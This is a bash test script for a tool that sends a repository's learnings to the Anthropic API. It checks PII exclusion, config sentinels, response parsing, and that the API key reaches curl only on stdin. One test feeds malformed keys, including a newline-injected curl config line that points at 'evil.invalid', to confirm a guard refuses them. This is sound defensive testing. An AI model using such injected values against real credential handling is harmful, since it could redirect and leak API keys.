#!/usr/bin/env bash
# Runtime contract has moved to apps/web-platform/server/inngest/functions/cron-compound-promote.ts
# (TR9 PR-11). This test script covers the retained hand-testing script only; it does NOT
# test the Inngest handler runtime contract (see test/server/inngest/cron-compound-promote.test.ts).
#
# Tests for scripts/compound-promote.sh.
#
# Covers Phase 2 of the compound-promotion-loop plan
# (knowledge-base/project/plans/archive/20260511-172959-2026-05-11-feat-compound-promotion-loop-plan.md):
#   T1: no promotion-config.yml → exit 0 + `::compound-promote-status::no-config`
#   T2: promotion-config.yml with `enabled: false` → exit 0 +
#       `::compound-promote-status::disabled`
#   T3: GDPR shell pre-pass excludes any learning matching the canonical PII
#       regex BEFORE the Anthropic call. We assert the script emits
#       `::compound-promote-pii-excluded::<path>` for the PII fixture AND that
#       the mocked curl is called with a corpus payload that omits that path.
#
# Isolation: each test builds a throwaway repo via `mktemp -d`, copies the
# tracked fixtures from tests/fixtures/compound-promote/learnings/ into it,
# and points the script at the temp root via COMPOUND_PROMOTE_FIXTURE_ROOT.
# GH_BIN / CURL_BIN env vars redirect the script to mock binaries so no real
# Anthropic call or `gh pr list` runs.
#
# Issue: #2720.

set -euo pipefail
# Canonical fixture-dir guard (BYTE-IDENTICAL to plugins/soleur/test/test-helpers.sh; fixture-dir-operand-assert.test.sh compares every copy).
assert_fixture_dir() {
  case "${1-}" in
    "") printf 'FATAL: fixture dir is EMPTY; git -C "" would operate on %s\n' "$PWD" >&2; exit 2 ;;
    */../*|*/..) printf 'FATAL: fixture dir %s contains ..; refusing\n' "$1" >&2; exit 2 ;;
    /proc/*|/sys/*|/dev/*) printf 'FATAL: fixture dir %s is a synthetic-fs path; refusing\n' "$1" >&2; exit 2 ;;
    /|//|/.) printf 'FATAL: fixture dir resolves to the filesystem root; refusing\n' >&2; exit 2 ;;
    /*) : ;;
    *)  printf 'FATAL: fixture dir %s is RELATIVE; refusing\n' "$1" >&2; exit 2 ;;
  esac
}


SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
SUT="$SCRIPT_DIR/compound-promote.sh"
REPO_ROOT="$(cd "$SCRIPT_DIR/.." && pwd)"
FIXTURES_SRC="$REPO_ROOT/tests/fixtures/compound-promote/learnings"

PASS=0
FAIL=0
TOTAL=0

# jq is REQUIRED, not optional: T7 and T8 are the only pins on the shell readers
# (#8392), so a jq-less runner skipping at exit 0 takes the whole parity guard
# with it and reports green. Refuse instead.
command -v jq >/dev/null 2>&1 || { echo "FATAL: jq missing — T7/T8 cannot run" >&2; exit 2; }

assert_eq() {
  local name="$1" expected="$2" actual="$3"
  if [[ "$expected" == "$actual" ]]; then
    echo "PASS: $name"
    PASS=$((PASS + 1))
  else
    echo "FAIL: $name"
    echo "  expected: $expected"
    echo "  actual:   $actual"
    FAIL=$((FAIL + 1))
  fi
  TOTAL=$((TOTAL + 1))
}

assert_contains() {
  local name="$1" needle="$2" haystack="$3"
  if [[ "$haystack" == *"$needle"* ]]; then
    echo "PASS: $name"
    PASS=$((PASS + 1))
  else
    echo "FAIL: $name"
    echo "  needle:   $needle"
    echo "  haystack: ${haystack:0:400}"
    FAIL=$((FAIL + 1))
  fi
  TOTAL=$((TOTAL + 1))
}

assert_not_contains() {
  local name="$1" needle="$2" haystack="$3"
  if [[ "$haystack" != *"$needle"* ]]; then
    echo "PASS: $name"
    PASS=$((PASS + 1))
  else
    echo "FAIL: $name"
    echo "  forbidden needle: $needle"
    echo "  haystack: ${haystack:0:400}"
    FAIL=$((FAIL + 1))
  fi
  TOTAL=$((TOTAL + 1))
}

# Instrument self-test (ADR-193): drive EVERY verdict-owning helper through both
# branches once and require both counters to move, before any real case. Review
# measured all three conditions -> `if true` at 28/28 green, exit 0, and separately
# measured every case commented out reporting PASS=0 FAIL=0 TOTAL=0, exit 0.
# Reports with printf + exit, never through the helpers it guards.
assert_eq           "self-test eq pass"  "1" "1"        >/dev/null
assert_eq           "self-test eq fail"  "1" "2"        >/dev/null
assert_contains     "self-test in pass"  "a" "xax"      >/dev/null
assert_contains     "self-test in fail"  "a" "xxx"      >/dev/null
assert_not_contains "self-test out pass" "a" "xxx"      >/dev/null
assert_not_contains "self-test out fail" "a" "xax"      >/dev/null
if [[ "$PASS" -ne 3 || "$FAIL" -ne 3 || "$TOTAL" -ne 6 ]]; then
  printf 'FATAL: verdict helpers are not dispatching (PASS=%s FAIL=%s TOTAL=%s)\n' \
    "$PASS" "$FAIL" "$TOTAL" >&2
  exit 2
fi
PASS=0; FAIL=0; TOTAL=0

# ONE owning tempdir with ONE trap (ADR-129 / lint-trap-tempfile-ownership rule (c)).
# Each case's trailing `rm -rf "$root"` only runs when the case reaches it; the FATAL
# `exit 2` paths and any mid-case death leak the whole skeleton.
#
# Ownership is established by redirecting TMPDIR rather than by passing make_temp_root's
# `mktemp -d` a destination. Both put every case root under $TMPROOT, but a destination
# argument costs the call its absoluteness proof: fixture-scan classifies bare `mktemp -d`
# as mktemp-abs and `mktemp -d "$R/c.XXXXXX"` as inheriting $R, so that spelling turned
# `$root` unresolvable and moved this file from 3 to 20 not-provably-absolute sites in
# plugins/soleur/test/fixture-relative-assert.baseline.txt. Measured, not reasoned.
TMPROOT="$(mktemp -d)"
trap 'rm -rf "$TMPROOT"' EXIT
export TMPDIR="$TMPROOT"

make_temp_root() {
  # Throwaway repo skeleton: matches the layout the SUT expects relative to
  # COMPOUND_PROMOTE_FIXTURE_ROOT (knowledge-base/project/learnings + optional
  # promotion-config.yml + scripts/retired-rule-ids.txt).
  local root
  root=$(mktemp -d)
  mkdir -p "$root/knowledge-base/project/learnings" "$root/scripts"
  # The always-loaded pair is a REQUIRED input: since ADR-151 the SUT refuses to
  # compute a byte budget from a partial corpus rather than reading a missing
  # file as 0 bytes (which invented phantom headroom). Every temp root therefore
  # ships both files; T6 overwrites them to pin an exact sentinel.
  printf 'idx\n' > "$root/AGENTS.md"
  printf 'core\n' > "$root/AGENTS.rules.md"
  echo "$root"
}

copy_fixtures() {
  # Mirror tests/fixtures/compound-promote/learnings/*.md into the temp root.
  local root="$1"
  cp "$FIXTURES_SRC"/*.md "$root/knowledge-base/project/learnings/"
}

make_mock_gh() {
  # gh stub: only `gh pr list --label self-healing/auto --state open` is called
  # by the SUT; returns an empty JSON array (zero open PRs → full week-cap
  # remaining).
  local path="$1"
  cat > "$path" <<'EOF'
#!/usr/bin/env bash
# Mock gh for compound-promote tests.
case "$*" in
  "pr list --label self-healing/auto --state open --json number --jq length")
    echo 0
    ;;
  *)
    echo "[]"
    ;;
esac
EOF
  chmod +x "$path"
}

make_mock_curl() {
  # curl stub: writes the request body (from -d "$REQUEST") to $CURL_CAPTURE
  # so the test can inspect which files appeared in the corpus payload, then
  # emits a canned Anthropic-shaped response (a single text content block
  # containing a valid empty JSON array — sufficient to exercise the response
  # parse path without staging cluster diffs).
  #
  # $3 overrides that response body, so a case can pin a DIFFERENT wire shape
  # (T7 uses a thinking-first body) without a near-copy of this helper.
  local path="$1" capture="$2" body="${3:-}"
  # The default must NOT be inlined into ${3:-…}: this JSON contains `}`, which
  # terminates the parameter expansion at the FIRST one. Measured — the body comes
  # back MANGLED, not truncated: `{"content":[{"type":"text","text":"[]"]}}` (a brace
  # consumed, the remainder appended literally), and the escaped form additionally
  # loses its quotes to quote removal. A separate statement avoids the whole class.
  if [[ -z "$body" ]]; then
    body='{"content":[{"type":"text","text":"[]"}],"stop_reason":"end_turn"}'
  fi
  cat > "$path" <<EOF
#!/usr/bin/env bash
# Capture the request payload for assertions.
CAPTURE="$capture"
# Record EVERY argument (NUL-separated, so a newline inside -d cannot forge an argument
# boundary) and, when the call asks for a config on stdin (--config - / -K -), the stdin
# bytes. These two sidecars are how the key-off-argv rows prove WHERE the credential went:
# a mock that only saw -d could not tell an argv header from a stdin one (D7).
printf '%s\0' "\$@" > "\$CAPTURE.argv"
_prev=""
for _a in "\$@"; do
  if [[ ( "\$_prev" == "--config" || "\$_prev" == "-K" ) && "\$_a" == "-" ]]; then
    cat > "\$CAPTURE.stdin"
  fi
  _prev="\$_a"
done
# Walk args, find -d <payload> or --data <payload>, write payload to capture.
while [[ \$# -gt 0 ]]; do
  case "\$1" in
    -d|--data|--data-raw)
      printf '%s' "\$2" > "\$CAPTURE"
      shift 2
      ;;
    *)
      shift
      ;;
  esac
done
# Emit the canned Anthropic response (default: empty clusters array).
printf '%s' '$body'
EOF
  chmod +x "$path"
}

# --- T1: no promotion-config.yml → exit 0 + no-config sentinel ----------------
t1_no_config_returns_noop() {
  local root; root=$(make_temp_root)
  copy_fixtures "$root"
  local gh_bin="$root/gh"; make_mock_gh "$gh_bin"
  local curl_bin="$root/curl"; make_mock_curl "$curl_bin" "$root/curl-capture.txt"

  local out exit_code=0
  out=$(COMPOUND_PROMOTE_FIXTURE_ROOT="$root" \
        GH_BIN="$gh_bin" \
        CURL_BIN="$curl_bin" \
        ANTHROPIC_API_KEY="fake-key-not-used" \
        bash "$SUT" 2>&1) || exit_code=$?

  assert_eq        "T1 exit code is 0"          "0" "$exit_code"
  assert_contains  "T1 emits no-config sentinel" \
                   "::compound-promote-status::no-config" "$out"
  assert_eq        "T1 mock curl never called"  "false" \
                   "$([[ -f "$root/curl-capture.txt" ]] && echo true || echo false)"
  rm -rf "$root"
}

# --- T2: promotion-config.yml with enabled:false → disabled sentinel ----------
t2_disabled_config_returns_noop() {
  local root; root=$(make_temp_root)
  copy_fixtures "$root"
  cat > "$root/knowledge-base/project/promotion-config.yml" <<'EOF'
enabled: false
EOF
  local gh_bin="$root/gh"; make_mock_gh "$gh_bin"
  local curl_bin="$root/curl"; make_mock_curl "$curl_bin" "$root/curl-capture.txt"

  local out exit_code=0
  out=$(COMPOUND_PROMOTE_FIXTURE_ROOT="$root" \
        GH_BIN="$gh_bin" \
        CURL_BIN="$curl_bin" \
        ANTHROPIC_API_KEY="fake-key-not-used" \
        bash "$SUT" 2>&1) || exit_code=$?

  assert_eq        "T2 exit code is 0"           "0" "$exit_code"
  assert_contains  "T2 emits disabled sentinel" \
                   "::compound-promote-status::disabled" "$out"
  assert_eq        "T2 mock curl never called"   "false" \
                   "$([[ -f "$root/curl-capture.txt" ]] && echo true || echo false)"
  rm -rf "$root"
}

# --- T3: GDPR shell pre-pass excludes PII fixtures before Anthropic call ------
# This test is the load-bearing safety assertion. The PII fixture
# (2026-05-11-pii-email.md) contains a synthesized `test@example.com` that
# matches the canonical PII regex. The script MUST emit a `pii-excluded`
# sentinel for it AND the corpus payload sent to (mocked) curl MUST omit it.
# Both conditions matter: the sentinel proves the script saw the file; the
# corpus check proves the file did not leak into the Anthropic-bound payload.
# Per the plan's "gate-absent vs gate-present" RED guidance, the second
# assertion is what would fail if the pre-pass were silently bypassed.
t3_gdpr_pre_pass_excludes_pii_files() {
  local root; root=$(make_temp_root)
  copy_fixtures "$root"
  cat > "$root/knowledge-base/project/promotion-config.yml" <<'EOF'
enabled: true
EOF
  local gh_bin="$root/gh"; make_mock_gh "$gh_bin"
  local curl_bin="$root/curl"; make_mock_curl "$curl_bin" "$root/curl-capture.txt"

  local out exit_code=0
  out=$(COMPOUND_PROMOTE_FIXTURE_ROOT="$root" \
        GH_BIN="$gh_bin" \
        CURL_BIN="$curl_bin" \
        ANTHROPIC_API_KEY="fake-key-for-mock" \
        bash "$SUT" 2>&1) || exit_code=$?

  assert_eq        "T3 exit code is 0"          "0" "$exit_code"
  assert_contains  "T3 emits enabled sentinel" \
                   "::compound-promote-status::enabled" "$out"
  assert_contains  "T3 emits pii-excluded sentinel for the email fixture" \
                   "::compound-promote-pii-excluded::knowledge-base/project/learnings/2026-05-11-pii-email.md" \
                   "$out"

  # Negative space: the corpus payload sent to curl MUST NOT include the
  # PII fixture path. This is the gate-present assertion.
  local payload=""
  [[ -f "$root/curl-capture.txt" ]] && payload=$(cat "$root/curl-capture.txt")
  assert_contains    "T3 curl captured (pre-pass did NOT short-circuit)" \
                     "messages" "$payload"
  assert_not_contains "T3 corpus payload OMITS the PII fixture path" \
                     "2026-05-11-pii-email.md" "$payload"
  # And the safe fixtures DO appear in the corpus.
  assert_contains    "T3 corpus payload INCLUDES safe-learning-one.md" \
                     "2026-05-11-safe-learning-one.md" "$payload"
  rm -rf "$root"
}

# --- T4: retired-rule pre-pass drops learnings referenced in retired-rule-ids.txt
# Reviewer #16: the original regex (`knowledge-base/project/learnings/[^ ]+\.md`)
# never matched rule-prune.sh's actual breadcrumb format. The fix broadens to
# `knowledge-base/[^ |]+\.md`. This test confirms the broader regex catches
# both learnings/ and constitution/skill paths in the breadcrumb column.
t4_retired_rule_pre_pass_excludes() {
  local root; root=$(make_temp_root)
  copy_fixtures "$root"
  cat > "$root/knowledge-base/project/promotion-config.yml" <<'EOF'
enabled: true
EOF
  # Synthesize a retired-rule row whose breadcrumb names safe-learning-one.md.
  cat > "$root/scripts/retired-rule-ids.txt" <<EOF
hr-synth-retired-test | 2026-05-11 | #0000 | retiring per knowledge-base/project/learnings/2026-05-11-safe-learning-one.md context
EOF
  local gh_bin="$root/gh"; make_mock_gh "$gh_bin"
  local curl_bin="$root/curl"; make_mock_curl "$curl_bin" "$root/curl-capture.txt"

  local out exit_code=0
  out=$(COMPOUND_PROMOTE_FIXTURE_ROOT="$root" \
        GH_BIN="$gh_bin" \
        CURL_BIN="$curl_bin" \
        ANTHROPIC_API_KEY="fake-key-for-mock" \
        bash "$SUT" 2>&1) || exit_code=$?

  assert_eq        "T4 exit code is 0" "0" "$exit_code"
  assert_contains  "T4 emits retired-excluded sentinel for safe-learning-one" \
                   "::compound-promote-retired-excluded::knowledge-base/project/learnings/2026-05-11-safe-learning-one.md" \
                   "$out"
  local payload=""
  [[ -f "$root/curl-capture.txt" ]] && payload=$(cat "$root/curl-capture.txt")
  assert_not_contains "T4 corpus OMITS the retired learning" \
                     "2026-05-11-safe-learning-one.md" "$payload"
  # safe-learning-two is NOT retired and is NOT PII; it must survive.
  assert_contains    "T4 corpus INCLUDES the non-retired safe-learning-two" \
                     "2026-05-11-safe-learning-two.md" "$payload"
  rm -rf "$root"
}

# --- T5: week-cap-reached short-circuits before any work --------------------
# Reviewer code-quality M3 + test-design top-3: untested branches in the SUT.
# When mock gh reports 2 open self-healing/auto PRs (= WEEK_CAP_DEFAULT), the
# script MUST emit week-cap-reached and exit 0 WITHOUT calling curl.
t5_week_cap_reached_short_circuits() {
  local root; root=$(make_temp_root)
  copy_fixtures "$root"
  cat > "$root/knowledge-base/project/promotion-config.yml" <<'EOF'
enabled: true
EOF
  # gh mock that reports 2 open PRs (== WEEK_CAP_DEFAULT) so REMAINING == 0.
  local gh_bin="$root/gh"
  cat > "$gh_bin" <<'EOF'
#!/usr/bin/env bash
case "$*" in
  *"pr list"*"self-healing/auto"*"--state open"*"--json number"*"--jq length"*) echo 2 ;;
  *) echo "[]" ;;
esac
EOF
  chmod +x "$gh_bin"
  local curl_bin="$root/curl"; make_mock_curl "$curl_bin" "$root/curl-capture.txt"

  local out exit_code=0
  out=$(COMPOUND_PROMOTE_FIXTURE_ROOT="$root" \
        GH_BIN="$gh_bin" \
        CURL_BIN="$curl_bin" \
        ANTHROPIC_API_KEY="fake-key-not-used" \
        bash "$SUT" 2>&1) || exit_code=$?

  assert_eq        "T5 exit code is 0"            "0" "$exit_code"
  assert_contains  "T5 emits week-cap sentinel"   "::compound-promote-week-cap::0" "$out"
  assert_contains  "T5 emits week-cap-reached"    "::compound-promote-status::week-cap-reached" "$out"
  # Most importantly: curl was never called (no payload captured).
  assert_eq        "T5 mock curl never called"    "false" \
                   "$([[ -f "$root/curl-capture.txt" ]] && echo true || echo false)"
  rm -rf "$root"
}

# --- T6: byte-budget sentinel emits live AGENTS payload size ----------------
# Reviewer agent-native #1: the budget MUST be computed in the driver, not
# just asserted in the prompt. Emits the sentinel so the workflow / aggregator
# / reviewer can see the live size. Assert the sentinel fires with both
# numeric fields populated.
t6_byte_budget_sentinel_emitted() {
  local root; root=$(make_temp_root)
  copy_fixtures "$root"
  cat > "$root/knowledge-base/project/promotion-config.yml" <<'EOF'
enabled: true
EOF
  # Synthesize stand-in AGENTS files so the driver has something to wc.
  printf 'idx\n' > "$root/AGENTS.md"
  printf 'core\n' > "$root/AGENTS.rules.md"
  local gh_bin="$root/gh"; make_mock_gh "$gh_bin"
  local curl_bin="$root/curl"; make_mock_curl "$curl_bin" "$root/curl-capture.txt"

  local out exit_code=0
  out=$(COMPOUND_PROMOTE_FIXTURE_ROOT="$root" \
        GH_BIN="$gh_bin" \
        CURL_BIN="$curl_bin" \
        ANTHROPIC_API_KEY="fake-key-for-mock" \
        bash "$SUT" 2>&1) || exit_code=$?

  assert_eq        "T6 exit code is 0"               "0" "$exit_code"
  # `idx\n` = 4 bytes, `core\n` = 5 bytes → total = 9. The sentinel reports the
  # HARD ceiling (ALWAYS_LOADED_CAP), which tracks B_ALWAYS_REJECT in
  # scripts/lint-agents-rule-budget.py — not the lower proposal budget.
  assert_contains  "T6 byte-budget sentinel with 9:46000" \
                   "::compound-promote-byte-budget::9:46000" "$out"
  rm -rf "$root"
}

# --- T7: a thinking-first Anthropic response still parses (#8392) -------------
# EXECUTION_MODEL rides the Sonnet line — was claude-sonnet-5 at this measurement
# (now 5.6; pinned in compound-promote.sh next to the
# jq reader). MEASURED, not assumed: a live prd fire on 2026-09-19 returned a
# thinking block at content[0] with the cluster JSON behind it, so the old reader
# saw "" while the answer was billed. (The bundled claude-api reference documents
# the thinking DISPLAY default for Sonnet 5, not the on-by-default claim — so the
# run is the evidence here, not the model card.) A fixed-position reader returns
# empty and the SUT hard-exits 1. The payload is deliberately NON-EMPTY: the
# default "[]" body makes a successful parse indistinguishable from the
# legitimate no-clusters outcome.
t7_thinking_first_response_parses() {
  local root; root=$(make_temp_root)
  copy_fixtures "$root"
  cat > "$root/knowledge-base/project/promotion-config.yml" <<'EOF'
enabled: true
EOF
  local gh_bin="$root/gh"; make_mock_gh "$gh_bin"
  local curl_bin="$root/curl"
  make_mock_curl "$curl_bin" "$root/curl-capture.txt" \
    '{"content":[{"type":"thinking","thinking":""},{"type":"text","text":"[{\"cluster_hash\":\"t7-thinking-first-sentinel\"}]"}],"stop_reason":"end_turn"}'

  local out exit_code=0
  out=$(COMPOUND_PROMOTE_FIXTURE_ROOT="$root" \
        GH_BIN="$gh_bin" \
        CURL_BIN="$curl_bin" \
        ANTHROPIC_API_KEY="fake-key-for-mock" \
        bash "$SUT" 2>&1) || exit_code=$?

  assert_eq        "T7 exit code is 0"  "0" "$exit_code"
  # The parse path was actually REACHED — the harness has arms (no-config,
  # disabled, week-cap) where curl is never called, so a bare exit-0 assertion
  # would pass on a short-circuit.
  assert_eq        "T7 curl WAS called (parse path reached)" "true" \
                   "$([[ -f "$root/curl-capture.txt" ]] && echo true || echo false)"
  assert_not_contains "T7 does NOT report empty content" \
                   "::error::Anthropic API returned empty content" "$out"
  # Decode the emitted clusters payload and look for the sentinel.
  local b64 decoded=""
  b64=$(printf '%s\n' "$out" | sed -n 's/^::compound-promote-clusters-json:://p' | tail -1)
  [[ -n "$b64" ]] && decoded=$(printf '%s' "$b64" | base64 -d 2>/dev/null || echo "")
  assert_contains  "T7 clusters payload carries the thinking-first sentinel" \
                   "t7-thinking-first-sentinel" "$decoded"
  rm -rf "$root"
}

# --- T8: the two shell readers share one jq program, and it selects by type ---
# scripts/learning-retrieval-bench.sh is the fourth reader of this shape and has
# no suite of its own; this row covers it behaviorally rather than by spelling.
t8_shell_jq_readers_are_identical_and_type_selecting() {
  local bench="$REPO_ROOT/scripts/learning-retrieval-bench.sh"
  local prog_promote prog_bench

  # Extract the jq program from the ASSIGNMENT that feeds the reader, with comment
  # lines stripped first. Two measured defeats of the previous `head -1` form:
  #   * a comment carrying the canonical spelling above a REVERTED live line made
  #     both assertions pass over the #8392 bug restored in production;
  #   * a second `.content` jq program earlier in the file was compared instead.
  # `|| true` is load-bearing: `grep`'s no-match exit 1 propagates through pipefail,
  # so the bare assignment aborted the suite BEFORE the guard below could report —
  # measured as exit 1 with no T8 line and no summary at all.
  extract_reader_jq() { # $1 = file, $2 = assignment anchor
    grep -v '^[[:space:]]*#' "$1" \
      | grep -E "^[[:space:]]*$2=" \
      | grep -o "jq -r '[^']*'" \
      | grep -F '.content' \
      | head -1 || true
  }
  prog_promote=$(extract_reader_jq "$SUT" 'CLUSTERS_TEXT')
  prog_bench=$(extract_reader_jq "$bench" 'text')

  # Non-empty guard: an extraction that found NOTHING must abort loudly, not
  # report a clean match of two empty strings.
  if [[ -z "$prog_promote" || -z "$prog_bench" ]]; then
    echo "FAIL: T8 INSTRUMENT FOUND NOTHING (promote='$prog_promote' bench='$prog_bench')"
    FAIL=$((FAIL + 1)); TOTAL=$((TOTAL + 1))
    return
  fi
  assert_eq        "T8 both shell readers use a byte-identical jq program" \
                   "$prog_promote" "$prog_bench"

  # Behavioral: run the extracted program against a thinking-first body.
  local body='{"content":[{"type":"thinking","thinking":""},{"type":"text","text":"t8-payload"}]}'
  local program extracted
  program=$(printf '%s' "$prog_promote" | sed "s/^jq -r '//; s/'$//")
  extracted=$(printf '%s' "$body" | jq -r "$program" 2>/dev/null || echo "")
  assert_eq        "T8 the shared jq program selects the text block by type" \
                   "t8-payload" "$extracted"
}

# --- T9 (argv-bearer sweep S2, D7): the API key rides stdin, never argv ---------
# The request used to carry `-H "x-api-key: $ANTHROPIC_API_KEY"` as an ARGUMENT of the curl
# process, readable by every local user in /proc/<pid>/cmdline. It now goes on a stdin
# config (`--config -`, fed by a process substitution). The mock records argv and stdin, so
# the row can say where the key went, not just that the call succeeded. The key is a
# synthetic canary; verdicts are found|absent so a failure never has to print it.
cp_has() { if [[ "$1" == *"$2"* ]]; then echo found; else echo absent; fi; }

make_enabled_root() { # -> a root with the safe fixtures and promotion enabled
  local root; root=$(make_temp_root)
  copy_fixtures "$root"
  cat > "$root/knowledge-base/project/promotion-config.yml" <<'EOF'
enabled: true
EOF
  printf '%s' "$root"
}

t9_api_key_travels_on_stdin_not_argv() {
  local root; root=$(make_enabled_root)
  local gh_bin="$root/gh"; make_mock_gh "$gh_bin"
  local curl_bin="$root/curl"; make_mock_curl "$curl_bin" "$root/curl-capture.txt"
  local canary="CANARY-t9-$$-$RANDOM"

  local out exit_code=0
  out=$(COMPOUND_PROMOTE_FIXTURE_ROOT="$root" GH_BIN="$gh_bin" CURL_BIN="$curl_bin" \
        ANTHROPIC_API_KEY="$canary" bash "$SUT" 2>&1) || exit_code=$?

  assert_eq "T9 exit code is 0" "0" "$exit_code"
  # Precondition: without a recorded call every "absent" below is vacuous.
  assert_eq "T9 precondition: the mock recorded the call's argv" "true" \
            "$([[ -s "$root/curl-capture.txt.argv" ]] && echo true || echo false)"
  local argv stdin_cfg first_arg
  argv=$(tr '\0' '\n' < "$root/curl-capture.txt.argv")
  stdin_cfg=""; [[ -f "$root/curl-capture.txt.stdin" ]] && stdin_cfg=$(cat "$root/curl-capture.txt.stdin")
  first_arg=$(head -n 1 <<<"$argv")
  assert_eq "T9 --disable is the FIRST curl argument (it aborts ~/.curlrc parsing)" "--disable" "$first_arg"
  assert_contains "T9 --noproxy is present" "--noproxy" "$argv"
  # The EXACT transport flags, in order: a value mutant (`--noproxy example.invalid`) keeps the word
  # `--noproxy` and re-enables ALL_PROXY/HTTPS_PROXY for the credentialed request.
  assert_eq "T9 --noproxy is the SECOND curl argument" "--noproxy" "$(sed -n 2p <<<"$argv")"
  assert_eq "T9 --noproxy's value is exactly '*' (every host bypasses any proxy)" "*" "$(sed -n 3p <<<"$argv")"
  assert_eq "T9 the silent-but-show-errors flags follow as -sS" "-sS" "$(sed -n 4p <<<"$argv")"
  # The WHOLE recorded argv, not a prefix (the same exactness check-deploy-script-parity.test.sh C15b
  # applies): a prefix pin stays green when `-k` (TLS verification off), `-L` (follow redirects with the
  # credential) or `http://` (the key in cleartext) is added after the first four tokens. Only the -d body
  # (non-secret corpus text, captured separately above) is masked; the endpoint is a LITERAL so a scheme
  # or host change is caught. Read NUL-delimited, so a newline inside a token cannot forge a boundary.
  local tok exact_argv="" masked_next=0
  while IFS= read -r -d '' tok; do
    if (( masked_next )); then tok="<-d body>"; masked_next=0
    elif [[ "$tok" == "-d" ]]; then masked_next=1; fi
    exact_argv+="$tok"$'\x1f'
  done < "$root/curl-capture.txt.argv"
  local us=$'\x1f' want_argv
  want_argv="--disable${us}--noproxy${us}*${us}-sS${us}https://api.anthropic.com/v1/messages${us}-H${us}anthropic-version: 2023-06-01${us}-H${us}content-type: application/json${us}-d${us}<-d body>${us}--config${us}-${us}"
  # Verdict only (exact|drift): a drifted argv could be one that carries the key, which must not be printed.
  assert_eq "T9 the recorded curl argv is EXACTLY the pinned transport set (no -k / -L / http:// can be added; only the -d body is masked)" \
            "exact" "$([[ "$exact_argv" == "$want_argv" ]] && echo exact || echo drift)"
  assert_contains "T9 the credential config is read from stdin" "--config" "$argv"
  assert_eq "T9 no x-api-key header is an argument" "absent" "$(cp_has "$argv" "x-api-key")"
  assert_eq "T9 the key bytes are in no argument" "absent" "$(cp_has "$argv" "$canary")"
  assert_eq "T9 the key is delivered as the stdin config header" "header = \"x-api-key: $canary\"" "$stdin_cfg"
  assert_eq "T9 the key never reaches the script's own output" "absent" "$(cp_has "$out" "$canary")"
  # The non-secret headers and the body stay arguments, and the payload capture still works.
  assert_contains "T9 anthropic-version stays an argument" "anthropic-version: 2023-06-01" "$argv"
  assert_contains "T9 the request payload is still captured from -d" "messages" "$(cat "$root/curl-capture.txt" 2>/dev/null)"
}

# --- T10: a key outside the shape class is refused BEFORE any call --------------
# The stdin config is a line-oriented grammar: a quote or newline inside the key would end
# the header value and let the rest be read as further config directives. The guard sits
# before the call, and the refusal is a marker plus exit 1 (this script has one failure
# class and its workflow step goes red on it), never an empty-content error after a 401.
t10_malformed_key_is_refused_before_any_call() {
  local marker_base="SOLEUR_CREDENTIAL_REFUSED script=compound-promote reason="
  local -a keys=('has space' 'quo"te' 'back\slash' 'semi;colon' 'dollar$x' "sq'uote"
                 $'tab\tkey' $'new\nzzline77' $'inj\nurl = "http://evil.invalid"' $'ctl\001key' $'del\177key')
  local -a want=(token_shape token_shape token_shape token_shape token_shape token_shape
                 control_char control_char control_char control_char control_char)
  local i root out exit_code n_ran=0 first_line
  for i in "${!keys[@]}"; do
    root=$(make_enabled_root)
    local gh_bin="$root/gh"; make_mock_gh "$gh_bin"
    local curl_bin="$root/curl"; make_mock_curl "$curl_bin" "$root/curl-capture.txt"
    exit_code=0
    out=$(COMPOUND_PROMOTE_FIXTURE_ROOT="$root" GH_BIN="$gh_bin" CURL_BIN="$curl_bin" \
          ANTHROPIC_API_KEY="${keys[$i]}" bash "$SUT" 2>&1) || exit_code=$?
    assert_eq "T10 [$i] exit code is 1" "1" "$exit_code"
    assert_eq "T10 [$i] the mock curl was never called" "false" \
              "$([[ -e "$root/curl-capture.txt.argv" ]] && echo true || echo false)"
    assert_eq "T10 [$i] exactly one marker with reason ${want[$i]}" "1" \
              "$(grep -cxF -- "${marker_base}${want[$i]}" <<<"$out" || true)"
    # The key (or its dangerous tail) is never echoed.
    first_line="${keys[$i]%%$'\n'*}"
    if [[ "${keys[$i]}" == *$'\n'* ]]; then
      assert_eq "T10 [$i] the key's second line is not echoed" "absent" "$(cp_has "$out" "${keys[$i]#*$'\n'}")"
    else
      assert_eq "T10 [$i] the key is not echoed" "absent" "$(cp_has "$out" "$first_line")"
    fi
    n_ran=$((n_ran + 1))
  done
  # A row floor cannot see a loop that runs zero times; this counter can.
  assert_eq "T10 inner counter: every hostile key ran" "${#keys[@]}" "$n_ran"
  assert_eq "T10 inner counter: every key has an expected reason" "${#keys[@]}" "${#want[@]}"

  # An EMPTY key keeps its pre-existing refusal (not the marker) and also makes no call.
  root=$(make_enabled_root)
  local gh_bin="$root/gh"; make_mock_gh "$gh_bin"
  local curl_bin="$root/curl"; make_mock_curl "$curl_bin" "$root/curl-capture.txt"
  exit_code=0
  out=$(COMPOUND_PROMOTE_FIXTURE_ROOT="$root" GH_BIN="$gh_bin" CURL_BIN="$curl_bin" \
        ANTHROPIC_API_KEY="" bash "$SUT" 2>&1) || exit_code=$?
  assert_eq "T10 empty key: exit code is 1" "1" "$exit_code"
  assert_contains "T10 empty key: keeps the not-set error" "ANTHROPIC_API_KEY not set" "$out"
  assert_eq "T10 empty key: the mock curl was never called" "false" \
            "$([[ -e "$root/curl-capture.txt.argv" ]] && echo true || echo false)"

  # MUST-PASS, not the canonical: a realistic key shape (underscores, dots, tildes, plus, slash,
  # equals) goes through. A guard that refused everything would satisfy every row above.
  root=$(make_enabled_root)
  local gh_bin="$root/gh"; make_mock_gh "$gh_bin"
  local curl_bin="$root/curl"; make_mock_curl "$curl_bin" "$root/curl-capture.txt"
  local real_shape='sk-ant-api03-Ab_Cd.Ef~Gh+Ij/Kl=-0123456789'
  exit_code=0
  out=$(COMPOUND_PROMOTE_FIXTURE_ROOT="$root" GH_BIN="$gh_bin" CURL_BIN="$curl_bin" \
        ANTHROPIC_API_KEY="$real_shape" bash "$SUT" 2>&1) || exit_code=$?
  assert_eq "T10 must-pass: a realistic key shape is accepted (exit 0)" "0" "$exit_code"
  assert_eq "T10 must-pass: it is delivered on stdin intact" "header = \"x-api-key: $real_shape\"" \
            "$(cat "$root/curl-capture.txt.stdin" 2>/dev/null)"
}

# --- T11: mutation. Remove the guard call -> the same hostile key reaches curl -----
# Proves T10's "never called" rows discriminate: without the guard the stdin config would
# carry an injected directive. The mutant needs the real lib/ beside it (the SUT sources
# its strip.sh from its own directory).
t11_guard_removal_is_caught() {
  local root; root=$(make_enabled_root)
  local mutdir="$root/mut"; mkdir -p "$mutdir"
